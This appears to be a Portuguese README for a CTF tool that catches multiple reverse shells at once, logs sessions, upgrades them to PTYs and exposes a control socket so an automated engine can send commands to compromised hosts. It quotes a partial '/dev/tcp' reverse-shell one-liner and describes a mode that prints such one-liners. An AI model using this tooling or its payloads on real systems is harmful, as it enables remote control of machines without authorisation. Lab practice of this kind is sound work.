# revlistener — catcher de reverse shell multi-sessão

**Substitui:** `nc -lvnp <porta>` (e o socat equivalente) usado para receber shells
reversos nos CTFs.

**Por que existe:** o `nc -lvnp` tem três limitações que atrapalham no meio de uma
exploração — (1) atende **uma** conexão por vez (a segunda shell é perdida); (2) não
registra a sessão; (3) não ajuda a virar PTY. Este binário escuta uma vez e aceita
**várias** shells ao mesmo tempo, cada uma com id e log próprio, deixa alternar entre
elas e tem atalho para promover a PTY.

## Build

```bash
cd programas/revlistener && go build -o revlistener .
```

Go puro: [main.go](main.go) (listener/multiplexação), [tty.go](tty.go) (raw mode via
`stty`, sem dependência), [jsonout.go](jsonout.go) (emissor NDJSON do `-json`).

## O que foi verificado

Testado com shells reversos reais (`bash -i >& /dev/tcp/...`): **múltiplas sessões
simultâneas** aceitas, cada uma logada em `session-<id>-<ip>.log`, e o processo **não
morre** em background (stdin fechado) — corrige o ponto em que o `nc` desiste.

## Modos

- **Interativo (TTY):** a primeira shell é anexada automaticamente; o terminal local
  entra em raw/-echo para a shell remota se comportar como um terminal. `Ctrl-]` volta ao
  menu sem matar a sessão.
- **Daemon (sem TTY / background):** fica escutando e logando; comandos vindos por pipe
  são enviados à sessão anexada. Ideal para deixar rodando enquanto se trabalha em outra
  frente (como o playbook recomenda em passos longos).

### Menu
`list` · `attach <id>` · `kill <id>` · `upgrade` (envia o one-liner de PTY) · `quit`

## Uso

```bash
revlistener -h

# como "nc -lvnp 4444", porém multi-sessão e com log
revlistener -p 4444

# promove a PTY sozinho e loga junto do writeup
revlistener -p 443 -u -l ctf-08/logs

# só imprimir os one-liners de reverse shell já apontando para a tun0
revlistener -p 4444 -payloads

# modo motor: NDJSON em stdout, uma linha por evento
revlistener -p 4444 -l ctf-08/logs -json | jq -c .

# canal de controle: mandar comando a uma sessão JÁ aberta, de outro processo
revlistener -p 4444 -json -ctl ctf-08/logs/rev.ctl
```

## `-ctl` (canal de controle)

O `-on-connect` resolve **um** instante: o comando que a shell nova recebe ao
conectar. Quem dirige a pós-exploração precisa de mais que isso — testar se a
shell está viva e quem ela é, escolher o downloader que aquele alvo tem,
reentregar o binário quando a primeira tentativa falha, confirmar o root no fim.
Com um disparo único, o motor entrega no escuro e torce; com o canal, ele
pergunta e responde.

`-ctl <socket>` abre um socket unix com um protocolo de uma linha por comando:

| comando | resposta |
|---|---|
| `send <id> <base64>` | `ok` ou `erro: …` |
| `sessoes` | uma linha `<id> <remote> <log>` por sessão, terminadas por `.` |
| `upgrade <id>` | `ok` (envia o one-liner de PTY) |
| `kill <id>` | `ok` |

O comando vai em **base64** para que uma linha de shell com aspas, espaço ou
quebra atravesse sem escape nenhum, e o protocolo continue sendo uma linha por
comando. A listagem termina em `.` sozinho: o cliente sabe onde ela acaba sem
depender de timeout nem de a conexão fechar.

O socket nasce com permissão `0600` e mora no diretório de log da execução. Ele é
uma porta para as shells capturadas — quem escreve nele executa comando no alvo —
e por isso não pode ser caminho previsível e aberto em `/tmp`.

```bash
printf 'send 1 %s\n' "$(printf 'id' | base64)" | nc -U ctf-08/logs/rev.ctl
```

## `-json` (NDJSON para o motor)

`-json` **acrescenta** um modo: sem a flag nada muda, e a saída de texto continua
byte-a-byte a de sempre. Com a flag, o **stdout carrega somente NDJSON** (uma linha por
evento, com flush imediato) e o progresso segue no **stderr**, conforme
[`EVENTOS.md`](../EVENTOS.md).

Eventos emitidos: `begin` (primeira linha), `session` por conexão aceita — emitido no
momento do accept, com `id`, `remote` e `local` — e `end` (última linha, também em erro e
no encerramento por `SIGTERM`).

**Onde vai a saída da shell:** com `-json` ela **não** vai para o stdout (senão o stream
deixaria de ser parseável) — fica apenas no arquivo de log da sessão, em
`<logdir>/session-<id>-<ip>_<porta>.log`. Sem `-json`, continua sendo ecoada no stdout
quando a sessão está anexada, exatamente como antes.

```console
$ revlistener -b 127.0.0.1 -p 4444 -l /tmp/rev -json | jq -c .
{"argv":["-b","127.0.0.1","-p","4444","-l","/tmp/rev","-json"],"kind":"begin","start":"2026-07-26T21:57:54Z","tool":"revlistener","v":1}
{"id":1,"kind":"session","local":"127.0.0.1:4444","remote":"127.0.0.1:41784","tool":"revlistener"}
{"count":1,"dur_ms":1871,"kind":"end","ok":true,"tool":"revlistener"}
```

`-h` e erro de uso continuam em texto puro no stderr, sem NDJSON. `-payloads` também é
modo informativo: imprime os one-liners em texto e sai, sem abrir stream.

Ao subir, ele **sugere o payload com o IP da tun0** (10.x) — o playbook exige que shells e
listeners fiquem sempre na tun0, nunca expostos à internet. Combine com o
[`ssrfscan`](../ssrfscan)/[`portscan`](../portscan) para achar por onde disparar o callback.
